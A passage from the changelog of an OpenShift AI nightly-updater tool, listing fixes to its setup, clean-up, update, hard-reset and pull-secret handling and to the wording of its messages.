  deleted, published to Models as a Service, reached through a gateway, or
  with token authentication on): Deploy is now disabled with the setup's
  reason, and the recipe's choice is disabled with it; the dialog opens on
  the first model the user may deploy that the setup accepts, as the
  recipe's choice does, not on a refused catalog default. The delete's
  confirmation names the token Secret and ServiceAccount when this tool made
  them, instead of "its token objects if it has them", and "Deploy a small
  CPU model of this tool's catalog here" is said only while Deploy a model is
  offered to the user.
- **A project's workbench is offered only as its setup and delete accept it
  (rc.2).** On the Environment page of a user who is not a cluster-admin,
  Set up workbench was offered while Set up would refuse the project's
  storage (not this tool's, being deleted, or mounted by another workbench or
  pod), Delete storage while another workbench or pod mounted the kept
  storage, and the workbench Delete let its "Also delete its storage" box be
  ticked for storage in use or not this tool's, which refused the whole
  Delete. Each is now disabled with the check's own reason, said once under
  the part, and the box is offered only for this tool's storage. The
  project recipe's Workbench step is disabled with the same reason (or the
  plan's problem), says a workbench this tool did not create or one being
  deleted is not changed rather than "Already set up", waits without a claim
  while the workbench is read, and shows the read's error with Try again
  when it fails.
- **A project recipe no longer offers MLflow sample data while MLflow is not
  available.** On the Environment page, Run a recipe in this project offered
  the MLflow sample data step while MLflow was not deployed (or not ready),
  and the run then failed at once. The step is now disabled with the samples
  read's own reason and "A cluster-admin sets this up.", as the playground
  step is without a usable chat model; while that read is pending it says it
  is checking. A failed run whose remaining step cannot succeed now says so
  next to Resume. A project admin who can set up the project's S3 storage is
  no longer told to ask a cluster-admin for a pipeline server.
- **MaaS Set up no longer offers recording user IDs while their setting is
  unknown.** When the MaasTenantConfig could not be read, the status row
  said "User IDs: unknown", but the Set up dialog still offered (and could
  send) Record user IDs. The checkbox is now disabled while the setting
  cannot be read, with the read error as the reason.
- **A project's pipeline server is offered and set up only behind its
  storage's network policy as set up.** The check that a project's S3
  storage can serve a pipeline server looked at who owns NetworkPolicy
  `nightly-s3-ingress`, not at its rules, so a policy widened in place (or
  one whose rules cannot be checked) showed "Network policy changed" next
  to a Set up pipeline server button, and that setup ran. The status and
  the setup now use the same check, which also needs the policy's rules as
  setup applies them; the setup says what is wrong with the policy, and
  Repair of the storage applies it again.
- **Observability Clean up keeps its record while the usage-logs user and
  bucket can come back.** With namespace `seaweedfs` there but no SeaweedFS
  Deployment, Clean up said it could not check the SeaweedFS user and
  bucket, finished, and removed the record that names them; SeaweedFS keeps
  them on its data PVC `seaweedfs-data`, so a Repair brought them back with
  nothing left to clean them up. Clean up now stops while that PVC is there
  (or cannot be read) and keeps the record: Repair the S3 storage so Clean
  up can delete them, or remove the S3 storage, then Clean up again.
  Without the PVC they are gone with it, and Clean up finishes.
- **Set up of a feature's prerequisites no longer changes a
  DataScienceCluster replaced since its check.** Set up checks the
  DataScienceCluster (Argo CD ownership, the components' states), then reads
  it again right before each write, also after a conflict. A
  DataScienceCluster deleted and created again in between was patched
  without that check. Set up now stops with a conflict when the one it
  reads is not the one it checked (another UID), before it records or
  changes anything in it; Set up again checks the new one.
- **The MaaS tab no longer offers Set up when GatewayClass
  `openshift-default` belongs to another controller.** Setup refuses such a
  class, but the status did not check it, so the tab offered a Set up that
  then failed. The status now uses setup's own gateway check: the refusal is
  shown on the MaaS gateway row, in the same words, and Set up is disabled.
- **The automatic restore no longer writes over a Subscription or catalog
  someone else created while it ran.** After a failed Update or Install a
  different build, the restore re-applied the previous Subscription with a
  forced server-side apply that matched any object of the name: one an
  administrator or an Argo CD sync recreated while the restore waited for the
  attempt's CSVs to go got the previous channel, source and startingCSV, and
  the message said "restored". The restore now reads the Subscription right
  before its write: with none there it creates the previous one (a create the
  API server refuses when one appeared since), the one it could not delete
  gets an apply bound to its uid and resourceVersion, and any other is left as
  it is and reported. The nightly CatalogSource that Install a different build
  deleted is put back the same way, and one created meanwhile is left alone
  and reported instead of getting the previous image.
- **Saving the pull secret no longer drops a change made at the same time.**
  Saving it read `kube-system/additional-pull-secret`, merged the quay.io/rhoai
  login and force-applied the whole config, so a registry login
  another writer changed in between was lost, and a Secret deleted in between
  was created again. The write now carries the uid and resourceVersion it
  read: a change made meanwhile fails it with a conflict that says so, and
  nothing is written.
- **Update, Install a different build and Refresh delete only the CSV they
  checked.** The installed CSV was deleted by name, so another build of the
  same version installed meanwhile (same CSV name) was deleted unchecked. The
  delete is now bound to the CSV's UID recorded before the first change; a
  replacement is left in place, by the operation and by its restore, and the
  operation stops and says so. A CSV that takes the name after the delete,
  while the operation waits for OLM to remove the old one, is handled the
  same way, and the restore deletes a CSV it did not see before only when the
  operation's own Subscription could have installed it.
- **Update deletes only the old InstallPlan it checked.** Update (and Update
  under GitOps) deleted the InstallPlan the Subscription referenced by name,
  so a plan someone else created under that name meanwhile was deleted
  unchecked. The delete is now bound to the UID in the Subscription's
  `installPlanRef`, recorded before the first change; a replacement is left
  in place and the log says so. Deleting the old plan only tidies up, so
  Update goes on.
- **Update no longer takes over a nightly catalog or Subscription created
  while it ran.** Update force-applied CatalogSource `rhoai-catalog-dev`
  after deleting the previous one (or when there was none), and the
  Subscription after the old CSV was deleted, which took over one someone
  else created under that name in between. Update now creates both with a
  create-only request, as the restore does: one that appeared meanwhile is
  left as it is, by Update and by its restore, and Update stops with a
  conflict that says so.
- A project S3 storage whose network policy cannot be read now shows it under
  "Network policy cannot be checked" on the Environment page, not "Network
  policy changed": the status says the policy was not verified
  (`networkPolicyUnverified`), so a read failure no longer reads as a change.
- **Update deletes only the Subscription and nightly catalog it checked.**
  Before replacing the catalog, Update deleted the Subscription and the
  CatalogSource `rhoai-catalog-dev` by name, so one someone else (an
  administrator or an Argo CD sync) put in place meanwhile was deleted
  unchecked. Both deletes are now bound to the UIDs recorded before the first
  change; a replacement is left in place, and Update stops with a conflict
  that says so.
- **Manual InstallPlan approval is bound to the plan that was checked.** The
  approval now carries the plan's resourceVersion, so a plan OLM recreated
  under the same name (for another CSV) between the check and the approval is
  read and checked again instead of being approved.
- A feature whose component is turned off no longer names the
  DataScienceCluster to a user who is not a cluster-admin. This covers the
  project actions' refusals and capabilities, the workbench and model
  registry status, and the workbench and playground checks. The playground
  status already worked this way.

- **MaaS Set up is off while its gateway check would refuse.** With no MaaS
  gateway and a `maas-gateway-options` ConfigMap in `openshift-ingress` that
  this tool did not create, the MaaS tab planned "Create Gateway" and offered
  Set up, which then refused. Status and Set up now use one check: the MaaS
  gateway row and the disabled Set up button give the refusal's words, and
  the tab no longer says "Set up runs" while Set up is off.
- **Workbench Set up is off while its storage would be refused.** In a project
  with no workbench, a `nightly-workbench-storage` this tool did not create,
  one being deleted, kept storage another workbench mounts, or kept storage
  whose users cannot be read left Set up on, and Set up refused. The status
  now carries Set up's own storage check, and the button gives its reason.
- **Set up pipeline server is offered only when the project's S3 storage can
  serve one.** The button followed the storage's Deployment alone, so it stayed
  on with the storage's Service, Secret or NetworkPolicy gone, and the setup
  refused. The storage status now reports the pipeline setup's own check.
- **The S3 storage tab no longer calls a namespace being deleted someone
  else's.** While namespace `seaweedfs` is being deleted, the tab says so;
  the advice to delete the namespace or ask its owner shows only for a
  namespace this tool did not create.
- **The inference gateway's description claims the token check only when it
  is on.** It said the gateway checks the caller's OpenShift token even
  while its AuthPolicy was missing or not enforced; it now says it does so
  once its AuthPolicy is enforced (the Authentication row shows the state).
- **Results say only what was observed (rc.1 claims audit).** A hard reset
  that stops after ending a Dashboard Dev session (saving its record or the
  DataScienceCluster delete fails) says the session was ended instead of
  "Nothing was changed". Observability Clean up reports the usage-logs
  Secret, SeaweedFS user and bucket as it found each (kept, deleted, gone
  with the storage, or not checkable) and keeps its record when the S3
  storage cannot be read, so Clean up again checks them. Models and MaaS
  actions drop MaaS publications that are gone only after the requested
  action succeeded, so a refusal comes before any write; Models teardown,
  whose checks need the drop first, names what it changed. A refused
  recipe Resume says this resume started
  no steps, not that nothing has run. A playground that failed and that
  this tool did not set up points to the dashboard's Gen AI studio.
- **A retired model is never advised to be deleted.** The MaaS spec-change
  refusal asks to change the fields back instead of deleting the model and
  setting it up again, and the Models tab's Delete confirmation warns that
  Set up cannot bring a retired model back.
- **Set up turns a DataScienceCluster component on from a fresh read.** The
  managementState patch carries the resourceVersion of a read right before
  it, is read again on a conflict, and the record keeps the value from that
  read, so Clean up puts back what was there.

- **The MaaS tab shows user IDs as unknown when the tenant cannot be
  read.** The User IDs line and its Turn off disappeared on a failed
  MaasTenantConfig read; it now says the setting is unknown, with the
  reason, and keeps Stop recording user IDs.
- **Deploy a model and the recipe's Model step are off while a model's setup
  would refuse.** A project's capabilities checked only that KServe is
  turned on, so both looked allowed while KServe had not run its dependency
  check yet, or named cert-manager, and the setup then refused. They now use
  the setup's own check and give its reason, in the same words; a model
  reached inside the cluster still deploys when KServe names only
  Connectivity Link or an operator this tool does not install.
- **A run that stops before its writes no longer says "Nothing was changed"
  when it moved field-ownership records.** Before checking an object this
  tool created, a run moves the tool's own field-ownership record of it to
  server-side apply, for real, so the API server's dry run tests the write
  that follows. When a dry run is refused, the project user cancels before
  the write, or a later check stops the run, the message now says that this
  tool changed no configuration and only moved those records, naming the
  objects. This covers models, the inference gateway (with a model, both are
  named), MaaS (Set up, publish, Change who can use them, the limit, Change
  database), S3 storage (Set up, Secure, pipeline servers on it or on a
  project's own storage, a project's S3 storage) and usage logs. An object
  moved by an earlier run still gets "Nothing was changed".
- **A hard reset whose new DataScienceCluster was deleted offers only
  Dismiss.** When a hard reset had created its DataScienceCluster and that
  one was deleted later, the Components page said the reset never created
  a replacement and offered **Finish the hard reset**, which the server then
  refused. The page now offers what the server does: it says the reset's
  DataScienceCluster is gone, that **Create DataScienceCluster** creates the
  release default again without the old name and namespaces, and offers
  **Dismiss this hard reset**.
- **View progress lands on the part the action works on.** A user's View
  progress on a project action's banner opened their Environment page at the
  top. It now scrolls to the card the action acts on (Models for a model's
  deploy, Workbench for a workbench action, the recipe card for a project
  recipe, and so on) and moves the focus to its heading. For this,
  `GET /api/operation` now gives each project action's operation type
  (`type`) in a user's answer too; it says nothing the label does not.
- **Deploy a model and the recipe's Model step give the real reason they are
  off.** When the whole action was refused (a prerequisite missing, a cluster
  operation running, the project being deleted), they said that what you may
  do in the project could not be checked and to refresh the page. They now
  give the refusal's own reason. An allowed action without an answer for the
  offered models still stays off.
- **Model registry: the sample step names the sample it registered.** In a
  registry set up before 5.0.0, Set up completes that registry's earlier
  sample (Qwen2.5 0.5B Instruct) but said the current sample was registered.
- **Test sign-in Clean up says what was already gone.** An object that Set up
  recorded and that was gone before Clean up ran was listed as deleted. Clean
  up now lists it under "Already gone".
- **A running project action's banner offers View progress.** A banner for
  an action this tab did not start (another tab, the API, another person)
  had only Cancel. A cluster-admin's View progress opens the read-only view
  of what the server records (project, who started it, its latest
  progress), which follows the action until it ends. A user's opens their
  Environment page on the action's project, which now reads the project's
  parts as often as during its own actions while one runs there, and reads
  everything again once it ends; there is no link on that page itself, or
  where the Environment page is off (gitops profile).

- **Models prerequisites follow KServe's dependency check.** On RHOAI 3.7
  KServe's dependency check names Red Hat Connectivity Link for every
  LLMInferenceService, inside the cluster too, and **Set up what Models
  needs** then said it was set up without a word about it. Set up now
  installs up front what the check can name that the chosen way of reaching
  a model uses, and waits until KServe sees it: cert-manager always,
  Connectivity Link for a gateway or MaaS. A model reached inside the
  cluster does not use Connectivity Link (live on 3.7: it is Ready and
  answers without it), so Set up and the tab say KServe reports it not
  installed, as a note. What the check names that this tool does not
  install is a note for a cluster-admin too. Set up waits until KServe has run the check (and
  fails, without naming anything to install, when it does not run in
  time). A model setup while KServe is still starting says so ("try again
  in a few minutes") instead of naming missing dependencies.
- **A model's setup follows KServe's dependency check as Set up what Models
  needs does.** A model setup (Models tab, recipe step, a project's model)
  refused whenever the check named anything but Connectivity Link ("KServe
  cannot serve LLMInferenceServices yet"), while Set up what Models needs
  ended set up with a note for the same report; on OpenShift KServe reports
  the check as informational. A model setup now stops only while KServe has
  not run the check yet, or while it names what Set up what Models needs
  installs for the model's way of being reached (cert-manager always,
  Connectivity Link through a gateway or MaaS), and points to **Set up what
  Models needs**; otherwise it goes on with the same note. For an operator
  this tool does not install, the note quotes KServe and says only that
  this tool does not block on it. A project user's refusal and note name
  neither the operator nor KServe's message. For a model reached through
  MaaS, the confirmation of Set up what Models needs now lists Connectivity
  Link up front (the MaaS tab still makes its Kuadrant instance), instead of
  Set up installing it only once KServe named it.
- **A model's failing container is named by its role in plain words.** The
  setup, a project's model action and the Models tab said "container main
  (the model's runtime)" and "container storage-initializer (KServe's
  storage-initializer, which downloads the model)"; they now say "the model
  server (container main)" and "the model download step (container
  storage-initializer)". No kubelet or registry text is shown, as before.

- **No blank band above Run recipe.** On a user's project page the recipe
  card's Run recipe button sat in a form action group, whose extra top
  margin left an empty band under the parts; the form's own spacing now
  sets the gap.

- **Clean up dialogs say "volume", not "PersistentVolumeClaim".** Clean up
  everything and a recipe project's Clean up listed what a project holds as
  "PersistentVolumeClaim <name>", and a workbench's storage as
  "PersistentVolumeClaim nightly-workbench-storage". They now read "Volume
  <name>" and "Storage nightly-workbench-storage", as the rest of the app
  does, with the names in code style; the refusal's message says the same.
  What a confirmation sends back is unchanged. The S3 namespace's other
  objects no longer quote the API server's error when a list fails (only
  its HTTP status).

- **Diagnostics, Aggregated APIs: a Service that no longer exists is not
  called "down".** For an APIService whose Service is gone and that has no
  `olm.owner`, Observed ended with "the backing service is down: check its
  pods", though there is no Service whose pods could be checked. With
  nothing on the APIService saying who made it, it now asks to find the
  operator or install that created it before removing anything, with the
  command that shows its uid, Service reference, owner references and
  olm.owner labels; with a label, Helm release or owner reference, it asks
  to check that first. Both rest on the Service read again now: one that
  exists again reads as possibly recovering, and one that cannot be read
  says so. Neither suggests a removal.

- **Test sign-in (Keycloak): a Clean up that leaves the keys to you says so
  first.** When Clean up could not verify that the test users' MaaS API keys
  are revoked, its final message began with "The test sign-in is cleaned up"
  and what it kept, and the dialog read "stopped" in red. The message now
  starts with the step left (confirm that the keys are revoked, with the
  commands on the MaaS tab), then what this Clean up revoked, then what was
  deleted and what stays; the dialog and its notification show a warning,
  "Check the test users' MaaS API keys", and the keys step shows a warning
  icon instead of a failure. When the commands that list the keys cannot be
  given, the message starts with that and asks to run Clean up again, as the
  MaaS tab offers. What it says was deleted lists only the objects this run
  deleted (a same-name replacement it kept is not among them). The error
  code (`keys_unverified`) and what Clean up does are unchanged.

- **Release notes stay within what a GitHub release allows.** The GitHub
  Release of v5.0.0-alpha.4 failed with HTTP 422 "body is too long (maximum
  is 125000 characters)": the notes carry the whole [5.0.0] section, about
  144k by then (the release was then created by hand from the tag, with the
  same assets). `release.sh notes` now keeps the notes under 120000 bytes
  (`NOTES_MAX_BYTES`): above that, the install block and the head stay, Added,
  Changed and Fixed become a link to CHANGELOG.md of the tag
  (`NOTES_CHANGELOG_URL`, the public mirror by default), and Security and
  Known issues follow; if they are still too long they are cut at a whole
  line outside a code block, with the link. The budget must be between
  2000 and 124000 bytes, and the notes are measured again before they are
  printed.

- **A hard reset keeps this tool's mark on the fields it keeps.** Live on
  recipe-e2e4: a hard reset with "Keep the components you turned on" kept
  `aigateway`, `aigateway.modelsAsAService` and `kueue`, and hours later
  Clean up everything stopped at the MaaS platform ("aigateway.modelsAsAService
  ... was set after this tool's setup ... Nothing was deleted"). Clean up and
  MaaS Remove turn a DataScienceCluster field back only while the field
  manager that set it still owns it, and the recreated DSC's fields belonged
  to the create's manager alone. Before the delete, the hard reset now reads
  which of this tool's field managers (MaaS's `rhoai-nightly-updater-maas-dsc`,
  the Environment features' `rhoai-nightly-updater-dsc-<component>`) own each
  field it keeps, records that with the object it creates, and once the new
  DSC exists (also after **Finish the hard reset**) makes each manager an owner
  again: a server-side apply as that manager of only the field's current
  value, not forced, bound to the new DSC's UID and resourceVersion, so no
  value changes; a field someone set to another value meanwhile stays theirs.
  It then reads the DSC again and confirms each owner. The MaaS portal's
  mark, the annotation `rhoai-nightly-updater/maas-portal-previous` on the
  DSC, is carried the same way when the reset keeps the portal on (a merge
  patch of only that annotation as `rhoai-nightly-updater-maas-portal`, bound
  to the new DSC's UID and resourceVersion), so Clean up of MaaS turns the
  portal back off as before; when the reset does not keep it, the mark is
  dropped. The marks are read from the same read of the DSC that its delete
  is bound to, and only pairs this tool writes are kept; Finish refuses a
  record that names any other pair or a portal mark without a valid state,
  and its review covers the marks too. The record stays until the marks are
  back: when the reset stops after its create, the Components page offers
  **Finish the hard reset** for the DSC it created, which puts back only the
  marks. An apply never drops a field its manager already owns. A read that
  cannot confirm a mark says so, without the manual steps. When that fails, the
  reset still succeeds and says which fields lost the tool's mark and what
  that means (for MaaS: Clean up will ask you to turn MaaS off yourself), in
  its message and the activity log. On a cluster already in this state (a
  hard reset by an earlier version), the MaaS refusal and Clean up's "Not
  turned back" now also name a hard reset of this tool as a cause, with the
  same manual steps. No new permission: the apply is the existing `patch` on
  DataScienceClusters with the signed-in user's token.
- **Finish the hard reset finds the DataScienceCluster a reset created
  before it recorded that.** The record got phase `restoring-marks` and the
  new DataScienceCluster's UID only after the create, so a run stopped in
  between left a record **Finish the hard reset** refused (the
  DataScienceCluster exists), and the kept fields' owners and marks never
  came back. Each create of the new DataScienceCluster (the reset's and
  Finish's) now records a random create id and its start right before it
  is sent (after the list and the dry run; nothing is created when that
  write fails or takes too long for the create's window) and sends the id
  as annotation `rhoai-nightly-updater/create-id`, with `timeout=30s`. The
  Components page offers Finish for a DataScienceCluster that carries the
  record's id and was made during that create (from one minute before it
  to 90 seconds after), and Finish takes it as the reset's: it records its
  UID and phase, then puts back only the marks; it creates nothing. A
  DataScienceCluster without that id, made outside that window, being
  deleted, or a record of 5.0.0-alpha.4 or earlier (no id) is refused. The
  review binds the action (create, marks, or taking the DataScienceCluster)
  and the DataScienceCluster's UID, so a confirmed "creates nothing" never
  creates one and a confirmed create never takes one. While an earlier
  create of the reset may still be stored, the Components page says so,
  and neither Finish nor Create DataScienceCluster creates anything (both
  refuse on the server; the page also holds Create while it cannot tell);
  a create refused outright (4xx) does not hold them. The Finish dialog
  sends the token of what it showed, and closes when a refresh changes it.
  The id is not logged or returned by an API. No new permission.
- **Finish the hard reset, marks only, runs the operation guards.** With
  the DataScienceCluster the reset created present, Finish put back the
  marks without the create path's checks. It now runs the same ones first
  (the CRD's storage version, the marks the record names, the installed
  CSV, self-managed RHOAI, the running operator), and a failed one refuses
  with nothing written, in words about the marks rather than "Create the
  DataScienceCluster again".
- **No status or error quotes a kubelet's pull message any more.** A
  registry's answer can quote a redirect's signed URL, and since Kubernetes
  1.32 the kubelet's back-off message carries it too. Six more places
  passed the kubelet's message through: the Dashboard Dev page's image
  rows, the project S3 storage's status, SeaweedFS's setup (its "not ready"
  and "cannot start" results and logs), the storage migration's copy Job,
  the workbench state, and Diagnostics' pods stuck creating whose newest
  Warning event is a failed pull. They now say the reason, the image, the
  kind of error and `oc describe pod <pod> -n <namespace>` for the full
  answer (the copy Job's, whose pod is deleted, without the command). The
  same now holds for every image reason the kubelet sets, not only
  ErrImagePull, ImagePullBackOff, InvalidImageName and ErrImageNeverPull:
  ImageInspectError, the container runtime's RegistryUnavailable and
  SignatureValidationFailed, and the security profile pulls of newer
  Kubernetes; and for a FailedCreatePodSandBox event of a sandbox image
  that could not be pulled (Diagnostics, a model's progress). A long image
  reference no longer cuts the command off. A test now fails when code
  starts decoding a container's waiting or terminated message, calling a
  function that returns one, or reading events, until that reader is
  reviewed.

- **Dashboard Dev leaves a dashboard workload's own opt-out alone.** Deploy
  and Revert removed `opendatahub.io/managed` from every Dashboard-owned
  Deployment, whatever its value and whoever set it, although
  `opendatahub.io/managed: "false"` is the platform's documented user
  opt-out (ODH-ADR-Operator-0008); the legacy revert had the same bug once
  (fixed in October). They now change it only where this tool's legacy PR
  flow set it, shown by its record
  (`rhoai-nightly-updater.opendatahub.io/original-managed`): the recorded
  value comes back (or the annotation goes) and the record is removed. Any
  other opt-out stays. Deploy refuses before changing anything when such a
  Deployment would keep a container off the selected build, naming it and
  the `oc annotate deployment/<name> -n <namespace> opendatahub.io/managed-`
  command that removes the
  opt-out; otherwise Deploy and Revert note it. Such an opt-out alone no
  longer reads as an active Dashboard Dev session, and the log no longer
  blames "an older version" for it. Revert, and an RHOAI operation that
  reverts first, stop while such an opt-out keeps a Deployment on a
  Dashboard Dev build (the session stays; the message names it and the
  command), and the same opt-out left by the PR flow of early October,
  before the record existed, reads as an active override. A Revert without
  a session that restored or kept a workload's opt-out reports success
  only once the release images are back. Deploy reads the workloads again
  right before its first change and refuses when one changed during the
  registry lookups; the restore is bound to the resourceVersion it was
  decided on. A record without an explicit `present` (and `value`) is
  unreadable and keeps the current value, instead of reading as "absent".

- **No status quotes a rejected image reference.** For InvalidImageName the
  kubelet's message quotes the image reference it rejected, which can hold
  anything (a registry URL with a user and password), and a model's
  progress, the workbench state, the Dashboard Dev page's image rows, the
  project S3 storage, SeaweedFS, migration and MLflow statuses, the catalog
  check and Diagnostics showed that message or the reference.
  They now say "the image reference is not valid" and
  `oc describe pod <pod> -n <namespace>`; ErrImageNeverPull, whose message
  quotes the image too, says "the image is not on the node and its pull
  policy is Never". The kubelet's InspectFailed event of the same failure
  says "the image reference is not valid" (and any other InspectFailed
  event "the image cannot be inspected") with the describe command.
- **An RHOAI operation no longer waits for the dashboard pods to become
  Ready before it starts.** Update, Install a different build, Refresh and
  the hard reset end a Dashboard Dev session first, and that revert waited
  until the operator and every dashboard workload were Ready: on a nightly
  whose release dashboard pod never becomes Ready, every attempt timed out
  after 5 minutes and the operation that would replace it could not start.
  It now waits for the specs (the Platform owns the operator again, the
  opt-out and the session's images are gone, every Dashboard-owned
  workload's pod template has the release images, no opted-out workload is
  on a Dashboard Dev build), also requires the operator to have replicas,
  and starts the operation only when no override is left. Its log and the
  activity entry now say the session ended in the specs and name the
  Deployments not Ready yet, whose old pods may still serve the Dashboard
  Dev build until the release rolls out. Revert to default on the Dashboard
  Dev page still waits for Ready. Both refuse a paused Deployment whose
  rollout is not done (`spec.paused`), naming it and `oc rollout resume`.
  The hard reset ends the session only after its refusal checks, so a
  refusal still means nothing was changed; the module operators and the
  check right before its delete are read again after the revert and, when
  they refuse then, say that only the session was ended. A corrupt session
  annotation is removed only after one check. A message about an opt-out
  on a Dashboard Dev build names the build (PR or main, flavor,
  repository), not its image reference.
- **Revert to default keeps its record of a legacy opt-out until the
  release is back.** A Revert that restored `opendatahub.io/managed` on a
  workload of this tool's legacy PR flow removed the record at once; when
  the operator did not put the release image back in time, the next Revert
  found nothing left to wait for and reported success while the Dashboard
  Dev build still ran, and an RHOAI operation no longer saw the override.
  The record (`rhoai-nightly-updater.opendatahub.io/original-managed`) now
  stays until Revert sees the release images, so a retry waits again and
  Update, Reinstall, Refresh and the hard reset still revert first. It is
  dropped only for a workload Revert saw on the release images, bound to
  the UID and resourceVersion it saw and only when `opendatahub.io/managed`
  has the recorded value; a workload it could not match to the operator's
  image variables, or a missing `rhods-dashboard` Deployment, keeps the
  record and Revert says so.
- **An idle dashboard no longer stops an Update.** The check for a
  Dashboard Dev session before an RHOAI operation failed, with no way to
  confirm past it, when the `rhods-dashboard` Deployment had no Dashboard
  owner yet (awaiting adoption) or no dashboard container matched the
  operator's image variables. It now reads the dashboard Deployments once
  and decides only on the opted-out ones: an opt-out on a Dashboard Dev
  build reads as an override whatever its container is named, and Revert
  stops on it and names it as before; so does a `rhods-dashboard` that no
  Dashboard owns yet when it is opted out on a Dashboard Dev build. Nothing
  else stops the operation.

- **A hard reset no longer hangs on KServe while LLMInferenceServices
  exist.** Live on RHOAI 3.7.0-ea.1, a hard reset that brings `kserve` back
  listed an LLMInferenceService only under what stops working, deleted the
  DataScienceCluster, then failed after 10 minutes: the Kserve module CR
  stayed deleting (Degraded, `DeletionBlocked`), because the kserve module
  operator keeps its finalizer while any LLMInferenceService references its
  well-known LLMInferenceServiceConfigs, which every LLMInferenceService
  does. The hard reset, the soft reset and setting `kserve` to Removed now
  refuse before changing anything while an LLMInferenceService exists
  ("in use by LLMInferenceService <ns>/<name>, so its removal would hang;
  delete those models first"); one being deleted refuses until it is gone,
  and so does an MLflow CR being deleted for `mlflowoperator`. The check
  runs again right before the write: the hard reset's delete (after the
  dry runs and the end of a Dashboard Dev session) is now bound to the
  DSC's resourceVersion read at that check and refused when its spec
  changed since the review; the toggle, the soft reset and the Diagnostics
  fix check again right before their patch. The version-matched repair and
  Clean up turning `kserve` back to Removed check it too. The hard reset
  also checks the module CRs the DSC owns, not only the components its
  spec enables. A read that fails refuses, and so do a list answer without
  items and a 404 on the LLMInferenceService collection that discovery
  does not confirm. InferenceServices still only stop working while KServe
  is down. Not checked: ModelExpressServers, which also hold the Kserve CR
  (reading them needs a new permission). Diagnostics (Platform modules)
  now shows, for a module CR stuck deleting, the condition in which it says
  why its deletion is blocked (status True, a reason naming a deletion) and
  says to remove what it names; a False Ready condition is shown as
  evidence only. A hard reset that times out on such a CR quotes it, and
  its activity entry keeps only the CR and the reason.
- **A project recipe cancelled during a step reads as cancelled, not failed.**
  Live, a run cancelled while its model step ran ended Failed with "Step 1 of
  2 (Model ...) failed: Cancelled by the user who started it before this
  step. ... Delete removes it". A step its cancel stops at one of its safe
  points (the action answers errorCode `cancelled` and the run's cancel was
  asked for) now ends the run Stopped with errorCode `cancelled`
  ("Cancelled during Model ..., as asked. ..."); the step keeps the
  action's note of what stayed, says "during this step", and names the
  recipe's Clean up only when the step made its part. An errorCode
  `cancelled` without a cancel request (a wait that ended) stays a failure.
  The status says `cancelRequested` at once, and another member's view
  keeps no times.
- **Plain words in the project parts' and the project recipe's messages.**
  No more "recorded as this tool's", "PVC" or "PersistentVolumeClaim" in what
  users read: "this tool still manages it, so Delete removes it", "the
  storage volume nightly-s3-data and its files", "The pipeline server's run
  history (database volume mariadb-dspa) was deleted too", and a Clean up
  ends with "Removed what this recipe set up in <project>". A test keeps
  those words out of the project paths' messages. The project recipe's step
  catalog now carries each step's description, its usual and longest time
  and the steps it needs first; two step titles read "Pipeline server (on the
  project's S3 storage)" and "MLflow sample data".
- **Test sign-in (Keycloak): no "Finish setting up" during an unfinished clean-up.**
  After a Clean up that could not verify the test users' MaaS API keys (for
  example with Keycloak stopped), while Clean up still waits for the MaaS
  gateway to drop the realm, or while the gateway still accepts the realm
  after someone removed `spec.oidc` (also when the gateway cannot be read),
  Set up refuses before it changes anything (`cleanup_unfinished`) and the
  status plans none and says why. The MaaS tab shows that reason and offers
  only "I revoked them, finish clean-up" and "Try to revoke them again", in
  the warning at the top of the section; a revealed test-user password
  leaves the page when a change starts or the realm is disconnected.
- **A catalog pull that Quay refused to log in now says so first.** Live on
  ROSA Classic, Update stopped with "did not start; nothing was changed" and a
  wall of text that buried the cause: the nodes' `openshift-config/pull-secret`
  held an old token of the robot, while the token the updater saved worked.
  When a node's pull of a quay.io/rhoai image fails because Quay rejects the
  login (CRI-O's "unable to retrieve auth token: invalid username/password"
  right after the quay.io/rhoai source it pulled from, so a mirror's rejected
  login does not count), the message now starts with "The cluster's nodes
  could not log in to quay.io/rhoai: Quay rejected robot <name> for the
  nodes' pull." It says only what was observed: when the setup's own pull
  secret check has a verdict on the saved token, "The token saved in the
  updater's setup was accepted by Quay when the setup last checked it, at
  <time>" (or rejected too, to be replaced first); it does not say which
  credential a node sent. Where the nodes use `openshift-config/pull-secret`,
  it then says to check its quay.io/rhoai entry: click **Check that the nodes
  can pull**, and if it fails, update the entry (on a self-managed cluster
  with **Add to the nodes' pull secret**, on ROSA Classic or OpenShift
  Dedicated with the command; the updater still does not change the pull
  secret there). Wording the error reads no Secret and does not call Quay.
  The same words lead Update's and Reinstall's catalog checks, **Check that
  the nodes can pull**, the gitops profile (without a pull secret or saved
  token, which it does not read), the Diagnostics "Pull secret" check (a new
  `node-pull-login-rejected` problem, read from the nightly catalog's pod)
  and Diagnostics' image-pull problems of RHOAI pods. The robot is named only
  by the username in Quay's answer. The kubelet's message itself is no longer
  quoted in catalog pull errors, their logs or the new Diagnostics problem, as
  for OLM's bundle unpack: a registry error can carry a signed URL. They say
  the reason and the kind of error (for example "ErrImagePull: unauthorized")
  and the command that shows the kubelet's full answer (the pod's events, or
  `oc describe pod`). In the UI the "did not start" alert, a failed step (its
  step line and its alert) and the check's result show the first sentence,
  with the rest under **Show more**. The Pull secret card keeps **Check that
  the nodes can pull** while the nightly catalog runs: a READY catalog may
  run an image a node had cached, as on that cluster, and a failed check
  turns the card back to "Nodes can't pull" and offers **Add to the nodes'
  pull secret** again. No new permission.
- **A failed operation step shows one alert.** The progress card added a
  second alert, titled "operation_complete failed", that repeated the failed
  step's message. It now shows only the step's alert, or "The operation
  failed" when no step failed.
- **Other image pull errors no longer quote the kubelet's message either.**
  A registry's answer can quote a redirect's signed URL. Diagnostics'
  image-pull problems of RHOAI pods, a model's pull progress (its pod and its
  newest Failed event) and every workload state that shows a pod's failed
  pull now say the reason, the image, the kind of error (manifest unknown,
  unauthorized, timeout, registry not reachable, rate limited, and whether
  the mirrors failed too) and `oc describe pod <pod> -n <namespace>` for the
  full answer. InvalidImageName, which names only the image, is still
  shown. The kubelet's back-off is shown up to the image (`Back-off pulling
  image "<image>"`): since Kubernetes 1.32 the kubelet adds the previous pull
  error after it, the registry's raw answer, and of that only the kind is
  shown (for example `Back-off pulling image "<image>": unauthorized`). The
  model's mirror wait still reads the message to decide.
- **The web console's pull secret form, said plainly.** On the same cluster
  the entry was then edited in the OpenShift web console with
  "<robot>:<token>" in the Password field, so the login became
  user:user:token and Quay still rejected it. Wherever a message, the
  Diagnostics fix or the **Pull secret** card points to the command that sets
  the nodes' quay.io/rhoai entry by hand (it takes the base64 user:password
  token), it now adds: "In the web console's form, Username is the robot name
  and Password is only the token after the colon." The QUICKSTART says the
  same.
- **Wait a few minutes after fixing the nodes' login.** On the same cluster,
